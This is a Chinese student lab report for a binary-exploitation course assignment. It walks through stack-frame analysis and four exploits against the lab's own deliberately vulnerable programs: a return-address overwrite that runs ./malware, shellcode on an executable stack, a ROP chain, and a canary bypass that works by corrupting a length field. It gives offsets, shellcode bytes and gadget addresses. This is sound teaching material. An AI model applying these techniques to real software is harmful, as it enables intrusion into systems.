# Lab 3 AttackLab 实验报告

姓名：　　　　　学号：　　　　　日期：2026-11-27

实验环境：Ubuntu 24.04 (x86-64, glibc 2.39)，gdb 15.1 + GEF，Python 3.12.3；`attack/` 下四个文件 sha256 与仓库原始文件一致。

---

## 1 观察栈帧 input

**(1) 谁调用了 input？** 由 `main` 调用。GEF `trace` 显示 `#0 0x40197b → input()`、`#1 0x401ad1 → main()`；`main` 在 `0x401acc` 处 `call 0x401977 <input>`，`0x401ad1` 正是这条 `call` 的下一条指令。

![图 1 trace](figs/fig-1-1-trace.png)

**(2) 前三条指令在做什么？$rbp 的值来自哪里？**

~~~
0x401977  push rbp        ; 保存调用者的帧基址，rsp -= 8
0x401978  mov  rbp, rsp   ; 建立自己的栈帧，[rbp] 存的就是 main 的 rbp
0x40197b  sub  rsp, 0x10  ; 为 char expression[16] 分配空间
~~~

三条合称 prologue。断点处 `$rbp = 0x721000800fe0`，其中存放的 `0x721000800ff0` 来自 **main 的 rbp**（由 `push rbp` 压入）；main 的 rbp 又是它自己 prologue 建立的。每个函数的 `[rbp]` 都指向调用者的帧底，串起来就是调用栈。

**(3) `$rbp + 8` 处存的是什么？** 值为 `0x401ad1`（`main+0x0e`），是 `main` 调用 `input` 时的**返回地址**——`call` 指令自动把下一条指令地址压栈。

![图 2 栈上的 [rbp] 与 [rbp+8]](figs/fig-1-3-stack.png)

**(4) 哪条指令写入了 `[rbp+8]`？** `main` 中 `0x401acc` 的 `call 0x401977 <input>`。在 `0x401ac7` 下断点单步验证：执行前 `rsp = 0x721000800ff0`，执行 `call` 后 `rsp = 0x721000800fe8` 且 `[rsp] = 0x401ad1`，进入 `input` 后 `rbp = 0x721000800fe0`，`0x...fe8` 正是 `[rbp+8]`。

**(5) call / prologue / leave / ret 的作用**

| 动作 | 对栈的影响 | 作用 |
|---|---|---|
| `call` | `rsp -= 8`，压入返回地址 | 记住回来的路，跳进被调函数 |
| prologue | `rsp -= 8`（push rbp）再 `-= 16` | 保存调用者帧基址、建立新帧、分配局部变量 |
| `leave` | `rsp = rbp`，`pop rbp` | 丢弃局部变量区、恢复调用者帧基址 |
| `ret` | 弹栈并 `rsp += 8` | 把返回地址送进 `rip`，回到调用者 |

四者严格对称，函数返回后 `rsp` 与调用前完全一致。**返回地址固定在 `[rbp+8]`，而缓冲区在 `[rbp-0x10]`——这就是溢出的入口。**

---

## 2 不同长度的字符串测试

`expression` 只有 16 字节，`gets` 却无长度检查，还会补一个 `\0`。

**20 个 A（21 字节）**：程序不报错，正常打印 `Executing: echo $((...))` 和 `0`，然后回到循环再问一次。原因：21 字节只淹没保存的 rbp 的低 5 字节，**返回地址（偏移 24）完好**，而 `main` 之后不用 rbp 访存。

![图 3 20 个 A](figs/fig-2-1.png)

**32 个 A（33 字节）**：直接 `段错误（核心已转储）`，退出码 139。原因：偏移 24–31 正好是返回地址，被写成 `0x4141414141414141`，`ret` 时跳到不存在的地址。

![图 4 32 个 A](figs/fig-2-2.png)

**结论**：缓冲区起点到返回地址 = 16 + 8 = **24 字节 = 0x18**，这是后面所有 payload 的基础。

---

## 3 任务一：利用缓冲区溢出执行 ./malware

`input()` 先 `gets(expression)`，再 `strcpy(command_buf, expression)`；而 `eval()` 要到之后才给 `command_buf` 加 `echo $(()` 前缀。所以**把返回地址改成 `eval()` 里 `mov edi, command_buf; call system` 那条指令（`0x401a6b`）**，就能让 `system` 执行 `command_buf` 里的原始内容 `./malware`，跳过了拼接。

| 偏移 | 内容 | 作用 |
|---|---|---|
| 0x00 | `./malware\0` | 被 strcpy 进 command_buf |
| 0x0a | `AAAAAA` | 补齐 |
| 0x10 | `0x721000800fe8` | saved rbp → 返回地址槽 |
| 0x18 | `0x401a6b` | 覆盖返回地址 |
| 0x20 | `0x401880` | `exit@plt`，干净退出 |

> 缓冲区往上到 `0x721000801000` 就是 `mprotect` 设的 guard page，**只有 48 字节可写**，所以链不能长，跳进 `eval` 现成的调用最省空间。

![图 5 payload 与运行结果](figs/fig-3-2.png)

进程树证明 `dark-calc` 通过 `sh -c ./malware` 拉起了它，脚本因此判定引爆成功。

---

## 4 main 的机器码

~~~
(gdb) x/14xb 0x401ac3
0x401ac3: 0x55 0x48 0x89 0xe5 0xb8 0x00 0x00 0x00 0x00 0xe8 0xa6 0xfe 0xff 0xff
~~~

| 汇编 | 机器码 | 长度 | 区间 |
|---|---|---|---|
| `push rbp` | `55` | 1 | 0x401ac3 |
| `mov rbp, rsp` | `48 89 e5` | 3 | 0x401ac4–0x401ac6 |
| `mov eax, 0x0` | `b8 00 00 00 00` | 5 | 0x401ac7–0x401acb |

机器码在内存中**按字节从低地址向高地址连续存放**，多字节操作数**小端序**（如 `call` 后的 `a6 fe ff ff` 是负偏移 `-0x15a`，`0x401ad1 - 0x15a = 0x401977`）。指令变长，所以下一条指令的地址无法用固定步长推算，必须逐条解码；也正因为如此，从某条指令的中间字节开始解码就能得到新的“指令”——这是 ROP 的基础。

---

## 5 任务二：栈空间执行

`dark-calc` 的 `init_fixed_stack()`（0x401add）用 `mmap` 在 `0x721000000000` 造了一块 **RWX** 内存（`prot = 7`），两端各设一页 guard page，再由 `__wrap_main` 把 `rsp` 掰过去。于是**栈地址固定为 `0x721000800fd0` 且可执行**，可以把机器码写在栈上跳过去跑。

~~~
6a 04              push 4                  ; edi = 4
5f                 pop  rdi
b8 87 1a 40 00     mov  eax, 0x401a87     ; grade_eval
ff d0              call rax
eb 14              jmp  +0x14 → 0x...ff0  ; 跳过 grade_eval 会覆盖的 4 字节
...
b8 3c 00 00 00     mov  eax, 60
31 ff              xor  edi, edi
0f 05              syscall                ; exit(0)
~~~

`grade_eval` 的 prologue 有 `mov [rbp-4], edi`，会写 `0x721000800fdc` 这 4 个字节；若把退出代码紧跟在 `call` 后面就会被打掉，所以用一条短跳转把它挪到 `0x...ff0`。

![图 6 栈上 shellcode 执行结果](figs/fig-5-2.png)

---

## 6 任务三：ROP

`dark-calc-nx` 栈不可执行、栈地址随机，但**不是 PIE**（代码段固定 `0x400000`），所以改用代码段里的 gadget。`__libc_csu_init` 尾部字节为 `41 5c 41 5d 41 5e 41 5f c3`；**从 `0x401a33` 开始解码**得到 `5f c3`，即 `pop rdi; ret`。

| 偏移 | 值 | 作用 |
|---|---|---|
| 0x18 | `0x401a34` | `ret`，仅用于栈对齐 |
| 0x20 | `0x401a33` | `pop rdi; ret` |
| 0x28 | `4` | 参数 |
| 0x30 | `0x401978` | `grade_eval` |
| 0x38 | `0x4016e0` | `exit@plt` |

链首多放一个 `ret`：`call` 压入返回地址后函数入口要求 `rsp ≡ 8 (mod 16)`，直接跳进 `grade_eval` 时是 `≡ 0`，`printf` 内的 `movaps` 会崩。多弹一次正好补齐。

![图 7 ROP 链与结果](figs/fig-6-2.png)

---

## 7 任务四：绕过 Canary

`dark-log` 的栈帧：`expression[128]` @ `rbp-0x120`，`logMsg[128]` @ `rbp-0xa0`，`len` @ `rbp-0x20`，**canary @ `rbp-8`**，返回地址 @ `rbp+8`。

顺序覆盖必然经过 canary，且 canary 每次运行随机。但 `input()` 里那句 `memcpy(f.logMsg + f.len, f.expression, 128)` 的目的地址由 `len` 决定，而 **`len` 位于 canary 下方**：

~~~
目的地址 = (rbp - 0xa0) + 0xa8 = rbp + 8   ← 正好是返回地址
~~~

所以只要输入正好 `0x104` 字节（`gets` 补的 `\0` 落在 pad 里），就能**只改 `len`、一个字节都不碰 canary**，再让 `memcpy` 把 `expression` 的前 128 字节写到返回地址区。

前 128 字节 = `0x4018a4`(ret) + `0x4018a3`(pop rdi;ret) + `4` + `0x401677`(grade_eval) + `0`。

![图 8 canary payload 与结果](figs/fig-7-2.png)

打印后进程崩溃属预期：链上没有下一个地址，且输出已由 `grade_eval` 里的 `fflush` 刷出。

**思考：如何重排局部变量才能防住？** 把 `len` 这类“会被当作长度/指针使用”的字段挪到 **canary 之上**，或把 `expression` 放到结构体末尾紧邻 canary，使溢出第一时间撞上 canary；根本上则是取消“可变长度 + 指针运算”的组合（校验 `len` 范围、长度用常量）。现代编译器的变量重排（`-fstack-protector-strong`）做的正是前两条。

---

## 8 小结

| 任务 | 保护 | 手法 | 关键 |
|---|---|---|---|
| 一 | 无 | 覆盖返回地址跳进 `eval` 的 `system` 调用 | 24 字节偏移 |
| 二 | 无（栈被刻意做成 RWX + 固定地址） | 栈上 shellcode | 数据即代码 |
| 三 | NX + ASLR（非 PIE） | ROP | gadget 藏在指令中间、栈对齐 |
| 四 | NX + ASLR + Canary | 改 `len` 让 `memcpy` 跳过 canary | 溢出点与写入点分离 |

漏洞的根源是“信任外部输入”：`gets` 不查长度、`strcpy` 不查目标、`memcpy` 不查来源。而 NX、ASLR、Canary 各自挡住了某一种手法，攻击者就换一条路径——安全从来不是单一机制，而是多层机制叠加后的成本。
